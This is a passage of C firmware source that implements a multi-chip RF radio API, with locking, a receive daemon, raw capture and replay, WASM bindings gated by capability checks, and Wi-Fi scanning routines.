/**
 * @file akira_rf_api.c
 * @brief RF API — self-contained raw-RF stack for WASM/shell access
 */

#include "akira_api.h"
#include "akira_rf_api.h"
#ifdef CONFIG_AKIRA_WASM_RUNTIME
#include "akira_wasm_mem.h"
#endif
#include <runtime/security.h>
#include <zephyr/logging/log.h>
#include "connectivity/radio_interface.h"
#if defined(CONFIG_AKIRA_LR2021)
#include "../drivers/rf/lr2021.h"
#endif
#if defined(CONFIG_AKIRA_CC1121)
#include "../drivers/rf/cc1121.h"
#endif
#if defined(CONFIG_AKIRA_LR1121)
#include "../drivers/rf/lr1121.h"
#endif
#if defined(CONFIG_AKIRA_CC1101)
#include "../drivers/rf/cc1101.h"
#endif
#if defined(CONFIG_AKIRA_NRF24L01)
#include "../drivers/rf/nrf24l01.h"
#endif
#include <lib/mem_helper.h>
#include <string.h>
#include <zephyr/sys/util.h>
#include <zephyr/sys/atomic.h>
#include <akira_app_containment.h>

#ifdef CONFIG_WIFI
#include <zephyr/net/net_if.h>
#include <zephyr/net/net_mgmt.h>
#include <zephyr/net/wifi_mgmt.h>
#if defined(CONFIG_SOC_SERIES_ESP32S3) || defined(CONFIG_SOC_SERIES_ESP32)
#include <esp_wifi.h>
#endif
#endif

LOG_MODULE_REGISTER(akira_rf_api, CONFIG_AKIRA_LOG_LEVEL);

/* Serializes init/select/deinit AND data-path bus ops (single operator). */
static K_MUTEX_DEFINE(s_chip_lock);

/* Cooperative daemon pause: while set, the RX daemon parks at the top of its
 * loop and never grabs the chip lock, so a raw capture/replay can own the chip
 * without racing it. This is a SAFE stop/start — never k_thread_suspend() the
 * daemon, which could freeze it mid-recv while holding s_chip_lock (deadlock). */
static atomic_t s_rf_daemon_paused = ATOMIC_INIT(0);

static inline void akira_rf_daemon_pause(void)  { atomic_set(&s_rf_daemon_paused, 1); }
static inline void akira_rf_daemon_resume(void) { atomic_set(&s_rf_daemon_paused, 0); }

#define CHIP_LOCK_TIMEOUT_MS 2000

/* RX queue: the daemon fills it; akira_rf_receive() drains it (decoupled from
 * the chip). Shared, so defined here ahead of both users. */
#define RF_RX_MAX_PACKET    255
struct rf_rx_packet { uint8_t data[RF_RX_MAX_PACKET]; uint16_t len; };
K_MSGQ_DEFINE(s_rf_rx_msgq, sizeof(struct rf_rx_packet),
              CONFIG_AKIRA_RF_RX_QUEUE_DEPTH, 4);

static akira_rf_chip_t g_active_chip = AKIRA_RF_CHIP_NONE;
static radio_handle_t *g_active_handle = NULL;
/* Per-chip init tracking: init hardware once, then just swap active handle. */
static bool s_inited[AKIRA_RF_CHIP_MAX];

static radio_handle_t *map_chip_to_handle(akira_rf_chip_t chip)
{
    switch (chip) {
#if defined(CONFIG_AKIRA_LR2021)
    case AKIRA_RF_CHIP_LR2021:   return lr2021_get_handle();
#endif
#if defined(CONFIG_AKIRA_CC1121)
    case AKIRA_RF_CHIP_CC1121:   return cc1121_get_handle();
#endif
#if defined(CONFIG_AKIRA_LR1121)
    case AKIRA_RF_CHIP_LR1121:   return lr1121_get_handle();
#endif
#if defined(CONFIG_AKIRA_CC1101)
    case AKIRA_RF_CHIP_CC1101:   return cc1101_get_handle();
#endif
#if defined(CONFIG_AKIRA_NRF24L01)
    case AKIRA_RF_CHIP_NRF24L01: return nrf24l01_get_handle();
#endif
    default:                      return NULL;
    }
}

int akira_rf_init(akira_rf_chip_t chip)
{
    LOG_INF("RF init: chip=%d", chip);

    radio_handle_t *handle = map_chip_to_handle(chip);
    if (!handle) {
        LOG_ERR("Unsupported chip type: %d", chip);
        return -EINVAL;
    }

    if (k_mutex_lock(&s_chip_lock, K_MSEC(CHIP_LOCK_TIMEOUT_MS)) != 0) {
        return -EBUSY;
    }

    if (!handle->ops) {
        LOG_ERR("Radio %d has no ops (stub)", chip);
        k_mutex_unlock(&s_chip_lock);
        return -ENODEV;
    }

    int ret = 0;
    if (handle->ops->init) {
        ret = handle->ops->init(handle);
    }
    if (ret < 0) {
        LOG_ERR("Radio '%s' init failed: %d", handle->name, ret);
        k_mutex_unlock(&s_chip_lock);
        return ret;
    }

    int aret = radio_manager_acquire(handle, "rf");
    if (aret < 0) {
        LOG_ERR("Radio '%s' busy (owned elsewhere): %d", handle->name, aret);
        k_mutex_unlock(&s_chip_lock);
        return aret;
    }
    s_inited[chip] = true;
    g_active_chip = chip;
    g_active_handle = handle;

    k_mutex_unlock(&s_chip_lock);
    LOG_INF("RF radio '%s' initialized", handle->name);
    return 0;
}

int akira_rf_deinit(void)
{
    LOG_INF("RF deinit");

    if (k_mutex_lock(&s_chip_lock, K_MSEC(CHIP_LOCK_TIMEOUT_MS)) != 0) {
        return -EBUSY;
    }

    radio_handle_t *h = g_active_handle;
    if (h && h->ops && h->ops->deinit) {
        h->ops->deinit(h);
    }
    if (g_active_chip != AKIRA_RF_CHIP_NONE) {
        s_inited[g_active_chip] = false;
    }
    if (g_active_handle) {
        radio_manager_release(g_active_handle, "rf");
        g_active_handle = NULL;
    }
    g_active_chip = AKIRA_RF_CHIP_NONE;

    k_mutex_unlock(&s_chip_lock);
    return 0;
}

void akira_rf_note_chip_deinit(const radio_handle_t *handle)
{
    k_mutex_lock(&s_chip_lock, K_FOREVER);
    for (int chip = 0; chip < AKIRA_RF_CHIP_MAX; chip++) {
        if (chip != AKIRA_RF_CHIP_NONE &&
            map_chip_to_handle((akira_rf_chip_t)chip) == handle) {
            s_inited[chip] = false;
        }
    }
    k_mutex_unlock(&s_chip_lock);
}

int akira_rf_select(akira_rf_chip_t chip)
{
    LOG_INF("RF select: chip=%d", chip);

    if (chip == AKIRA_RF_CHIP_NONE) {
        return -EINVAL;
    }

    radio_handle_t *handle = map_chip_to_handle(chip);
    if (!handle) {
        LOG_ERR("Unsupported chip type: %d", chip);
        return -EINVAL;
    }

    if (k_mutex_lock(&s_chip_lock, K_MSEC(CHIP_LOCK_TIMEOUT_MS)) != 0) {
        return -EBUSY;
    }

    if (chip == g_active_chip) {
        k_mutex_unlock(&s_chip_lock);
        return 0;
    }

    /* Hardware-init the chip only on its first selection */
    if (!s_inited[chip]) {
        int ret = 0;
        if (handle->ops && handle->ops->init) {
            ret = handle->ops->init(handle);
        }
        if (ret < 0) {
            LOG_ERR("Radio %d init failed: %d", chip, ret);
            k_mutex_unlock(&s_chip_lock);
            return ret;
        }
        s_inited[chip] = true;
    }

    if (g_active_handle && g_active_handle != handle) {
        radio_manager_release(g_active_handle, "rf");
        g_active_handle = NULL;
        g_active_chip = AKIRA_RF_CHIP_NONE;
    }
    int aret = radio_manager_acquire(handle, "rf");
    if (aret < 0) {
        k_mutex_unlock(&s_chip_lock);
        return aret;
    }
    g_active_handle = handle;
    g_active_chip = chip;

    k_mutex_unlock(&s_chip_lock);
    LOG_INF("RF active radio set to chip=%d (%s)", chip, handle->name);
    return 0;
}

int akira_rf_send(const uint8_t *data, size_t len)
{
    if (!data || len == 0) return -EINVAL;
    if (k_mutex_lock(&s_chip_lock, K_MSEC(CHIP_LOCK_TIMEOUT_MS)) != 0) return -EBUSY;
    radio_handle_t *h = g_active_handle;
    int ret = (h && h->ops && h->ops->send) ? h->ops->send(h, data, len) : -ENODEV;
    k_mutex_unlock(&s_chip_lock);
    return ret;
}

int akira_rf_receive(uint8_t *buf, size_t max_len, uint32_t timeout_ms)
{
    if (!buf || max_len == 0) return -EINVAL;
    /* Pull from the daemon's RX queue rather than touching the chip directly —
     * the daemon owns the (continuous) RX path. Avoids racing the daemon for
     * the chip and works for both interrupt-driven and polling radios. */
    struct rf_rx_packet pkt;
    if (k_msgq_get(&s_rf_rx_msgq, &pkt, K_MSEC(timeout_ms)) != 0) {
        return 0;  /* timeout, no packet */
    }
    size_t n = (pkt.len < max_len) ? pkt.len : max_len;
    memcpy(buf, pkt.data, n);
    return (int)n;
}

int akira_rf_set_frequency(uint32_t freq_hz)
{
    LOG_DBG("RF set frequency: %u Hz", freq_hz);
    if (k_mutex_lock(&s_chip_lock, K_MSEC(CHIP_LOCK_TIMEOUT_MS)) != 0) return -EBUSY;
    radio_handle_t *h = g_active_handle;
    int ret = (h && h->ops && h->ops->set_frequency) ? h->ops->set_frequency(h, freq_hz) : -ENODEV;
    k_mutex_unlock(&s_chip_lock);
    return ret;
}

int akira_rf_set_power(int8_t dbm)
{
    LOG_DBG("RF set power: %d dBm", dbm);
    if (k_mutex_lock(&s_chip_lock, K_MSEC(CHIP_LOCK_TIMEOUT_MS)) != 0) return -EBUSY;
    radio_handle_t *h = g_active_handle;
    int ret = (h && h->ops && h->ops->set_power) ? h->ops->set_power(h, dbm) : -ENODEV;
    k_mutex_unlock(&s_chip_lock);
    return ret;
}

int akira_rf_set_modulation(radio_modulation_t mod)
{
    LOG_DBG("RF set modulation: %d", mod);
    if (k_mutex_lock(&s_chip_lock, K_MSEC(CHIP_LOCK_TIMEOUT_MS)) != 0) return -EBUSY;
    radio_handle_t *h = g_active_handle;
    int ret = (h && h->ops && h->ops->set_modulation) ? h->ops->set_modulation(h, mod) : -ENODEV;
    k_mutex_unlock(&s_chip_lock);
    return ret;
}

int akira_rf_set_spreading_factor(uint8_t sf)
{
    LOG_DBG("RF set LoRa SF: %u", sf);
    if (k_mutex_lock(&s_chip_lock, K_MSEC(CHIP_LOCK_TIMEOUT_MS)) != 0) return -EBUSY;
    radio_handle_t *h = g_active_handle;
    int ret = (h && h->ops && h->ops->set_spreading_factor) ? h->ops->set_spreading_factor(h, sf) : -ENODEV;
    k_mutex_unlock(&s_chip_lock);
    return ret;
}

int akira_rf_set_bandwidth(uint32_t bw_hz)
{
    LOG_DBG("RF set BW: %u Hz", bw_hz);
    if (k_mutex_lock(&s_chip_lock, K_MSEC(CHIP_LOCK_TIMEOUT_MS)) != 0) return -EBUSY;
    radio_handle_t *h = g_active_handle;
    int ret = (h && h->ops && h->ops->set_bandwidth) ? h->ops->set_bandwidth(h, bw_hz) : -ENODEV;
    k_mutex_unlock(&s_chip_lock);
    return ret;
}

int akira_rf_set_coding_rate(uint8_t cr)
{
    LOG_DBG("RF set LoRa CR: 4/%u", cr);
    if (k_mutex_lock(&s_chip_lock, K_MSEC(CHIP_LOCK_TIMEOUT_MS)) != 0) return -EBUSY;
    radio_handle_t *h = g_active_handle;
    int ret = (h && h->ops && h->ops->set_coding_rate) ? h->ops->set_coding_rate(h, cr) : -ENODEV;
    k_mutex_unlock(&s_chip_lock);
    return ret;
}

int akira_rf_get_rssi(int16_t *rssi)
{
    if (!rssi) return -EINVAL;
    if (k_mutex_lock(&s_chip_lock, K_MSEC(CHIP_LOCK_TIMEOUT_MS)) != 0) {
        *rssi = RADIO_RSSI_UNAVAILABLE; return -EBUSY;
    }
    radio_handle_t *h = g_active_handle;
    int ret;
    if (h && h->ops && h->ops->get_rssi) {
        ret = h->ops->get_rssi(h, rssi);
        if (ret == -ENOSYS) *rssi = RADIO_RSSI_UNAVAILABLE;
    } else {
        *rssi = RADIO_RSSI_UNAVAILABLE; ret = -ENODEV;
    }
    k_mutex_unlock(&s_chip_lock);
    return ret;
}

radio_handle_t *akira_rf_get_active_handle(void)
{
    return g_active_handle;
}

#ifdef CONFIG_AKIRA_RF_RX_DAEMON

#define RF_DAEMON_SLEEP_MS  100

static struct rf_rx_packet s_rf_poll_buf;

static void rf_rx_daemon_fn(void *p1, void *p2, void *p3)
{
    ARG_UNUSED(p1); ARG_UNUSED(p2); ARG_UNUSED(p3);
    while (1) {
        if (!g_active_handle) { k_msleep(RF_DAEMON_SLEEP_MS); continue; }
        radio_handle_t *h = g_active_handle;
        if (!h || !h->ops || !h->ops->recv) { k_msleep(RF_DAEMON_SLEEP_MS); continue; }
        if (atomic_get(&s_rf_daemon_paused)) { k_msleep(20); continue; }

        int n;
        if (h->ops->rx_wait) {
            /* Interrupt-driven continuous RX. recv() (under the lock, briefly)
             * arms continuous RX on first call and reads any pending packet
             * non-blocking. rx_wait() then blocks LOCK-FREE on the IRQ until the
             * next packet — the chip never leaves RX (no gap) and the lock is
             * free while idle (no starvation). */
            if (k_mutex_lock(&s_chip_lock, K_MSEC(CHIP_LOCK_TIMEOUT_MS)) != 0) {
                k_msleep(RF_DAEMON_SLEEP_MS); continue;
            }
            n = h->ops->recv(h, s_rf_poll_buf.data, RF_RX_MAX_PACKET, 0);
            k_mutex_unlock(&s_chip_lock);
            if (n <= 0) { h->ops->rx_wait(h, 1000); continue; }  /* wait next IRQ */
        } else {
            /* Polling radios: short window so the lock is released frequently. */
            if (k_mutex_lock(&s_chip_lock, K_NO_WAIT) != 0) {
                k_msleep(RF_DAEMON_SLEEP_MS); continue;
            }
            n = h->ops->recv(h, s_rf_poll_buf.data, RF_RX_MAX_PACKET, 2000);
            k_mutex_unlock(&s_chip_lock);
            if (n <= 0) { k_msleep(RF_DAEMON_SLEEP_MS); continue; }
        }
        LOG_DBG("RF RX %d bytes: %02x %02x %02x %02x %02x %02x %02x %02x",
                n,
                n > 0 ? s_rf_poll_buf.data[0] : 0, n > 1 ? s_rf_poll_buf.data[1] : 0,
                n > 2 ? s_rf_poll_buf.data[2] : 0, n > 3 ? s_rf_poll_buf.data[3] : 0,
                n > 4 ? s_rf_poll_buf.data[4] : 0, n > 5 ? s_rf_poll_buf.data[5] : 0,
                n > 6 ? s_rf_poll_buf.data[6] : 0, n > 7 ? s_rf_poll_buf.data[7] : 0);
        s_rf_poll_buf.len = (uint16_t)n;
        if (k_msgq_put(&s_rf_rx_msgq, &s_rf_poll_buf, K_NO_WAIT) == -ENOMSG) {
            struct rf_rx_packet discard;
            k_msgq_get(&s_rf_rx_msgq, &discard, K_NO_WAIT);
            k_msgq_put(&s_rf_rx_msgq, &s_rf_poll_buf, K_NO_WAIT);
        }
    }
}

K_THREAD_DEFINE(rf_rx_daemon, CONFIG_AKIRA_RF_DAEMON_STACK_SIZE,
                rf_rx_daemon_fn, NULL, NULL, NULL,
                CONFIG_AKIRA_RF_DAEMON_PRIORITY, 0, 0);

/* Stateless raw capture: pause the daemon, take the chip, stream into buf.
 * The lock timeout exceeds the daemon's one in-flight 2 s recv so we never
 * spuriously fail to acquire. */
int akira_rf_raw_capture(uint8_t *buf, size_t max_bytes,
                         uint32_t sample_rate_hz, uint32_t timeout_ms)
{
    if (!buf || max_bytes == 0) return -EINVAL;

    akira_rf_daemon_pause();
    int ret = -EBUSY;
    if (k_mutex_lock(&s_chip_lock, K_MSEC(5000)) == 0) {
        /* Read the active handle under the lock: another thread may have
         * deinit'd it between the pause and here. */
        radio_handle_t *h = g_active_handle;
        if (!h || !h->ops || !h->ops->raw_capture) {
            ret = -ENOSYS;
        } else if (!(h->capabilities & RADIO_CAP_RAW_MODE)) {
            ret = -ENOTSUP;
        } else {
            ret = h->ops->raw_capture(h, buf, max_bytes, sample_rate_hz, timeout_ms);
        }
        k_mutex_unlock(&s_chip_lock);
    }
    akira_rf_daemon_resume();
    return ret;
}

int akira_rf_raw_replay(const uint8_t *buf, size_t len,
                        uint32_t sample_rate_hz, uint32_t repeat)
{
    if (!buf || len == 0) return -EINVAL;

    akira_rf_daemon_pause();
    int ret = -EBUSY;
    if (k_mutex_lock(&s_chip_lock, K_MSEC(5000)) == 0) {
        radio_handle_t *h = g_active_handle;
        if (!h || !h->ops || !h->ops->raw_replay) {
            ret = -ENOSYS;
        } else if (!(h->capabilities & RADIO_CAP_RAW_MODE)) {
            ret = -ENOTSUP;
        } else {
            ret = h->ops->raw_replay(h, buf, len, sample_rate_hz, repeat);
        }
        k_mutex_unlock(&s_chip_lock);
    }
    akira_rf_daemon_resume();
    return ret;
}

int akira_rf_recv_pop(uint8_t *buf, size_t max_len, uint32_t timeout_ms)
{
    if (!buf || max_len == 0) return -EINVAL;
    struct rf_rx_packet pkt;
    k_timeout_t t = (timeout_ms == 0) ? K_NO_WAIT : K_MSEC(timeout_ms);
    int ret = k_msgq_get(&s_rf_rx_msgq, &pkt, t);
    if (ret < 0) return ret;
    size_t copy = MIN(pkt.len, max_len);
    memcpy(buf, pkt.data, copy);
    return (int)copy;
}

#else
int akira_rf_recv_pop(uint8_t *buf, size_t max_len, uint32_t timeout_ms)
{
    ARG_UNUSED(buf); ARG_UNUSED(max_len); ARG_UNUSED(timeout_ms);
    return -ENOSYS;
}
#endif /* CONFIG_AKIRA_RF_RX_DAEMON */

#ifdef CONFIG_AKIRA_WASM_RUNTIME

#include <runtime/akira_runtime.h>

/* WASM Native export API
 *
 * Every native that drives a chip runs inside akira_native_critical_enter/
 * exit: it holds s_chip_lock (and the SPI bus) while the driver works, and a
 * stop must never k_thread_abort() the app thread there — that would leak the
 * lock and leave the radios unusable until reboot. The bracketed work is
 * bounded: chip-lock waits <= 5 s, and raw capture/replay <= RF_RAW_MAX_CALL_MS.
 * Waits for packets hold no lock and run in short slices that honour a stop. */

BUILD_ASSERT(AKIRA_MAX_WASM_INSTANCES <= 32, "RF slot bitmask is 32-bit");

#define RF_WAIT_SLICE_MS          100u
#define RF_WAIT_MAX_MS            60000u
#define RF_TX_MAX_BYTES           RF_RX_MAX_PACKET
#define RF_RAW_MAX_CALL_MS        2000u   /* one capture/replay call, all repeats */
#define RF_RAW_REPEAT_OVERHEAD_MS 15u     /* driver's ~10 ms inter-repeat gap */
#define RF_RAW_MIN_RATE_HZ        1000u
#define RF_RAW_MAX_RATE_HZ        500000u

/* bit n: slot n drove the RF API; used so a slot that never touched RF leaves
 * the shell's/another app's radio alone on teardown. */
static atomic_t s_rf_app_slots;
/* Slot currently inside a raw capture/replay (-1: none). A fault there leaves
 * s_chip_lock held and the daemon paused; the release hook resumes the daemon. */
static int s_rf_raw_slot = -1;

/* Run a chip-touching call so a stop cannot abort the app mid-call. */
#define RF_CRITICAL(env, expr)                  \
    ({                                          \
        akira_native_critical_enter(env);       \
        int rf_crit_ret_ = (expr);              \
        akira_native_critical_exit(env);        \
        rf_crit_ret_;                           \
    })

static int rf_note_slot(wasm_exec_env_t exec_env)
{
    int slot = akira_runtime_slot_of_exec_env(exec_env);

    if (slot >= 0 && slot < AKIRA_MAX_WASM_INSTANCES) {
        atomic_set_bit(&s_rf_app_slots, slot);
    }
    return slot;
}

#ifdef CONFIG_AKIRA_RF_RX_DAEMON
/* Pop one packet, waiting at most timeout_ms (capped at RF_WAIT_MAX_MS) in
 * RF_WAIT_SLICE_MS slices so a stop is honoured promptly and no app-chosen
 * timeout is passed straight to the kernel. Holds no lock.
 *  0 = packet; -ENOMSG = empty (timeout 0); -EAGAIN = timed out after waiting;
 *  -ECANCELED = the app is being stopped. */
static int rf_pop_sliced(wasm_exec_env_t exec_env, struct rf_rx_packet *pkt,
                         uint32_t timeout_ms)
{
    uint32_t left = MIN(timeout_ms, RF_WAIT_MAX_MS);

    for (;;) {
        uint32_t slice = MIN(left, RF_WAIT_SLICE_MS);
        int ret = k_msgq_get(&s_rf_rx_msgq, pkt,
                             slice ? K_MSEC(slice) : K_NO_WAIT);

        if (ret == 0) {
            return 0;
        }
        if (slice == 0) {
            return -ENOMSG;  /* non-blocking and empty */
        }
        left -= slice;
        if (akira_runtime_stop_requested(exec_env)) {
            return -ECANCELED;
        }
        if (left == 0) {
            return -EAGAIN;
        }
    }
}
#endif /* CONFIG_AKIRA_RF_RX_DAEMON */

/* True if an app other than @p slot is driving the RF API. */
bool akira_rf_api_used_by_other(int slot)
{
    atomic_val_t v = atomic_get(&s_rf_app_slots);

    if (slot >= 0 && slot < AKIRA_MAX_WASM_INSTANCES) {
        v &= ~(atomic_val_t)BIT(slot);
    }
    return v != 0;
}

/* Release everything RF app @p slot left running: resume the RX daemon if the
 * slot died inside a raw capture/replay, purge the RX queue, and drop RF
 * ownership of the active chip so the mesh or another app can claim it. No-op
 * if the slot never used the RF API. Idempotent; may run on any thread. */
void akira_rf_api_release(int slot)
{
    if (slot < 0 || slot >= AKIRA_MAX_WASM_INSTANCES) {
        return;
    }
    if (!atomic_test_and_clear_bit(&s_rf_app_slots, slot)) {
        return;  /* never touched the RF API: leave the shell's radio alone */
    }

    if (s_rf_raw_slot == slot) {
        /* Died inside a raw capture/replay (a fault — a stop never aborts
         * inside the critical section). The daemon was left paused. */
        s_rf_raw_slot = -1;
        akira_rf_daemon_resume();
    }
#ifdef CONFIG_AKIRA_RF_RX_DAEMON
    k_msgq_purge(&s_rf_rx_msgq);
#endif
    /* Drops radio_manager ownership + powers the active chip down, so the mesh
     * or another app can acquire it. Uses a timed chip lock, so it cannot hang
     * even if the dead thread held the lock. */
    (void)akira_rf_deinit();
    LOG_INF("RF: released resources of app slot %d", slot);
}

int akira_native_rf_select(wasm_exec_env_t exec_env, int chip)
{
    AKIRA_CHECK_CAP_OR_RETURN(exec_env, AKIRA_CAP_RF_TRANSCEIVE, -EPERM);
    rf_note_slot(exec_env);
    return RF_CRITICAL(exec_env, akira_rf_select((akira_rf_chip_t)chip));
}

int akira_native_rf_recv_pop(wasm_exec_env_t exec_env, uint32_t buf_ptr,
                             uint32_t max_len, uint32_t timeout_ms)
{
    AKIRA_CHECK_CAP_OR_RETURN(exec_env, AKIRA_CAP_RF_TRANSCEIVE, -EPERM);

    if (max_len == 0)
        return -EINVAL;

#ifdef CONFIG_AKIRA_RF_RX_DAEMON
    /* A packet is at most RF_RX_MAX_PACKET bytes: validate exactly the span
     * that can be written. */
    uint32_t span = MIN(max_len, (uint32_t)RF_RX_MAX_PACKET);
    uint8_t *buf = (uint8_t *)akira_wasm_ptr_to_native(exec_env, buf_ptr, span);
    if (!buf)
        return -EFAULT;

    rf_note_slot(exec_env);
    struct rf_rx_packet pkt;
    int ret = rf_pop_sliced(exec_env, &pkt, timeout_ms);
    if (ret < 0)
        return ret;
    size_t copy = MIN((size_t)pkt.len, (size_t)span);
    memcpy(buf, pkt.data, copy);
    return (int)copy;
#else
    ARG_UNUSED(buf_ptr);
    ARG_UNUSED(timeout_ms);
    return -ENOSYS;
#endif
}

int akira_native_rf_send(wasm_exec_env_t exec_env, uint32_t payload_ptr, uint32_t len)
{
    AKIRA_CHECK_CAP_OR_RETURN(exec_env, AKIRA_CAP_RF_TRANSCEIVE, -EPERM);

    if (len == 0 || len > RF_TX_MAX_BYTES)
        return -EINVAL;

    /* payload_ptr is a raw app offset (signature "(ii)i"); validate base+len. */
    uint8_t *ptr = (uint8_t *)akira_wasm_ptr_to_native(exec_env, payload_ptr, len);
    if (!ptr)
        return -EFAULT;

    rf_note_slot(exec_env);
    return RF_CRITICAL(exec_env, akira_rf_send(ptr, len));
}

int akira_native_rf_receive(wasm_exec_env_t exec_env, uint32_t buffer_ptr,
                             uint32_t max_len, uint32_t timeout_ms)
{
    AKIRA_CHECK_CAP_OR_RETURN(exec_env, AKIRA_CAP_RF_TRANSCEIVE, -EPERM);

    if (max_len == 0)
        return -EINVAL;

#ifdef CONFIG_AKIRA_RF_RX_DAEMON
    uint32_t span = MIN(max_len, (uint32_t)RF_RX_MAX_PACKET);
    uint8_t *ptr = (uint8_t *)akira_wasm_ptr_to_native(exec_env, buffer_ptr, span);
    if (!ptr)
        return -EFAULT;

    rf_note_slot(exec_env);
    struct rf_rx_packet pkt;
    int ret = rf_pop_sliced(exec_env, &pkt, timeout_ms);
    if (ret == -ECANCELED)
        return ret;
    if (ret < 0)
        return 0;  /* timeout, no packet (historical rf_receive contract) */
    size_t copy = MIN((size_t)pkt.len, (size_t)span);
    memcpy(ptr, pkt.data, copy);
    return (int)copy;
#else
    ARG_UNUSED(buffer_ptr);
    ARG_UNUSED(timeout_ms);
    return -ENOSYS;
#endif
}

int akira_native_rf_set_frequency(wasm_exec_env_t exec_env, uint32_t freq_hz)
{
    AKIRA_CHECK_CAP_OR_RETURN(exec_env, AKIRA_CAP_RF_TRANSCEIVE, -EPERM);
    rf_note_slot(exec_env);
    return RF_CRITICAL(exec_env, akira_rf_set_frequency(freq_hz));
}

int akira_native_rf_set_modulation(wasm_exec_env_t exec_env, int mod)
{
    AKIRA_CHECK_CAP_OR_RETURN(exec_env, AKIRA_CAP_RF_TRANSCEIVE, -EPERM);
    rf_note_slot(exec_env);
    return RF_CRITICAL(exec_env, akira_rf_set_modulation((radio_modulation_t)mod));
}

int akira_native_rf_set_spreading_factor(wasm_exec_env_t exec_env, int sf)
{
    AKIRA_CHECK_CAP_OR_RETURN(exec_env, AKIRA_CAP_RF_TRANSCEIVE, -EPERM);
    if (sf < 6 || sf > 12) return -EINVAL;
    rf_note_slot(exec_env);
    return RF_CRITICAL(exec_env, akira_rf_set_spreading_factor((uint8_t)sf));
}

int akira_native_rf_set_bandwidth(wasm_exec_env_t exec_env, uint32_t bw_hz)
{
    AKIRA_CHECK_CAP_OR_RETURN(exec_env, AKIRA_CAP_RF_TRANSCEIVE, -EPERM);
    rf_note_slot(exec_env);
    return RF_CRITICAL(exec_env, akira_rf_set_bandwidth(bw_hz));
}

int akira_native_rf_set_coding_rate(wasm_exec_env_t exec_env, int cr)
{
    AKIRA_CHECK_CAP_OR_RETURN(exec_env, AKIRA_CAP_RF_TRANSCEIVE, -EPERM);
    if (cr < 5 || cr > 8) return -EINVAL;
    rf_note_slot(exec_env);
    return RF_CRITICAL(exec_env, akira_rf_set_coding_rate((uint8_t)cr));
}

int akira_native_rf_get_rssi(wasm_exec_env_t exec_env)
{
    AKIRA_CHECK_CAP_OR_RETURN(exec_env, AKIRA_CAP_RF_TRANSCEIVE, -EPERM);
    int16_t rssi = 0;
    rf_note_slot(exec_env);
    int ret = RF_CRITICAL(exec_env, akira_rf_get_rssi(&rssi));
    if (ret < 0) {
        return ret;
    }
    return (int32_t)rssi;
}

int akira_native_rf_set_power(wasm_exec_env_t exec_env, int8_t dbm)
{
    AKIRA_CHECK_CAP_OR_RETURN(exec_env, AKIRA_CAP_RF_TRANSCEIVE, -EPERM);
    rf_note_slot(exec_env);
    /* The driver clamps to the PA's limits for the current band. */
    return RF_CRITICAL(exec_env, akira_rf_set_power(dbm));
}

#if defined(CONFIG_WIFI) && defined(CONFIG_AKIRA_RF_FRAMEWORK)

/* ── Spectrum scan (per-channel max RSSI) ────────────────────────────── */
#define WIFI_SCAN_MAX_CHANNELS 14
#define WIFI_SCAN_TIMEOUT_MS   5000

struct wifi_scan_ctx {
    int8_t  rssi[WIFI_SCAN_MAX_CHANNELS];
    uint8_t seen[WIFI_SCAN_MAX_CHANNELS];
    struct k_sem done;
};

static struct wifi_scan_ctx g_wifi_scan_ctx;
static struct net_mgmt_event_callback g_wifi_scan_cb;
static bool g_wifi_scan_cb_reg;

static void wifi_scan_event_handler(struct net_mgmt_event_callback *cb,
                                     uint64_t event, struct net_if *iface)
{
    ARG_UNUSED(cb);
    ARG_UNUSED(iface);

    if (event == NET_EVENT_WIFI_SCAN_RESULT) {
        const struct wifi_scan_result *entry =
            (const struct wifi_scan_result *)cb->info;
        if (entry && entry->channel >= 1 &&
            entry->channel <= WIFI_SCAN_MAX_CHANNELS) {
            int ch = entry->channel - 1;
            if (!g_wifi_scan_ctx.seen[ch] ||
                entry->rssi > g_wifi_scan_ctx.rssi[ch]) {
                g_wifi_scan_ctx.rssi[ch] = entry->rssi;
                g_wifi_scan_ctx.seen[ch] = 1;
            }
        }
    } else if (event == NET_EVENT_WIFI_SCAN_DONE) {
        k_sem_give(&g_wifi_scan_ctx.done);
    }
}

int akira_native_wifi_scan_rssi(wasm_exec_env_t exec_env,
                                 uint32_t buf_ptr, uint32_t buf_len)
{
    wasm_module_inst_t module_inst = wasm_runtime_get_module_inst(exec_env);
    if (!module_inst) {
        return -1;
    }

    AKIRA_CHECK_CAP_OR_RETURN(exec_env, AKIRA_CAP_RF_TRANSCEIVE, -EPERM);

    if (buf_len < WIFI_SCAN_MAX_CHANNELS) {
        return -EINVAL;
    }

    int8_t *dst = (int8_t *)akira_wasm_ptr_to_native(exec_env, buf_ptr, WIFI_SCAN_MAX_CHANNELS);
    if (!dst) {
        return -EFAULT;
    }

    struct net_if *iface = net_if_get_wifi_sta();
    if (!iface) {
        LOG_ERR("wifi_scan_rssi: no STA interface");
        return -ENODEV;
    }

    (void)memset(g_wifi_scan_ctx.rssi, RADIO_RSSI_UNAVAILABLE,
                 sizeof(g_wifi_scan_ctx.rssi));
    (void)memset(g_wifi_scan_ctx.seen, 0, sizeof(g_wifi_scan_ctx.seen));
    k_sem_init(&g_wifi_scan_ctx.done, 0, 1);

    if (!g_wifi_scan_cb_reg) {
        net_mgmt_init_event_callback(&g_wifi_scan_cb,
                                     wifi_scan_event_handler,
                                     NET_EVENT_WIFI_SCAN_RESULT |
                                     NET_EVENT_WIFI_SCAN_DONE);
        net_mgmt_add_event_callback(&g_wifi_scan_cb);
        g_wifi_scan_cb_reg = true;
    }

    LOG_INF("Starting WiFi scan for spectrum analysis");

    int ret = net_mgmt(NET_REQUEST_WIFI_SCAN, iface, NULL, 0);
    if (ret) {
        LOG_ERR("WiFi scan request failed: %d", ret);
        return ret;
    }

    ret = k_sem_take(&g_wifi_scan_ctx.done, K_MSEC(WIFI_SCAN_TIMEOUT_MS));
    if (ret) {
        LOG_WRN("WiFi scan timed out, returning partial results");
    }

    for (int i = 0; i < WIFI_SCAN_MAX_CHANNELS; i++) {
        dst[i] = g_wifi_scan_ctx.rssi[i];
    }

    return WIFI_SCAN_MAX_CHANNELS;
}

/* ── AP scan (full wifi_scan_result records) ─────────────────────────── */

#define WIFI_APS_MAX          64
#define WIFI_AP_ENTRY_SIZE    48    /* sizeof(akira_wifi_ap_t) — must match SDK */
#define WIFI_APS_TIMEOUT_MS   8000

/*
 * Wire struct — layout MUST stay in sync with akira_wifi_ap_t in akira_api.h.
 * Natural alignment gives 48 bytes; verified with BUILD_ASSERT below.
 */
struct wifi_ap_wire {
    uint8_t  ssid[33];      /* +0  null-terminated SSID */
    uint8_t  bssid[6];      /* +33 BSSID (MAC) */
    uint8_t  channel;       /* +39 2.4 GHz channel 1-14 */
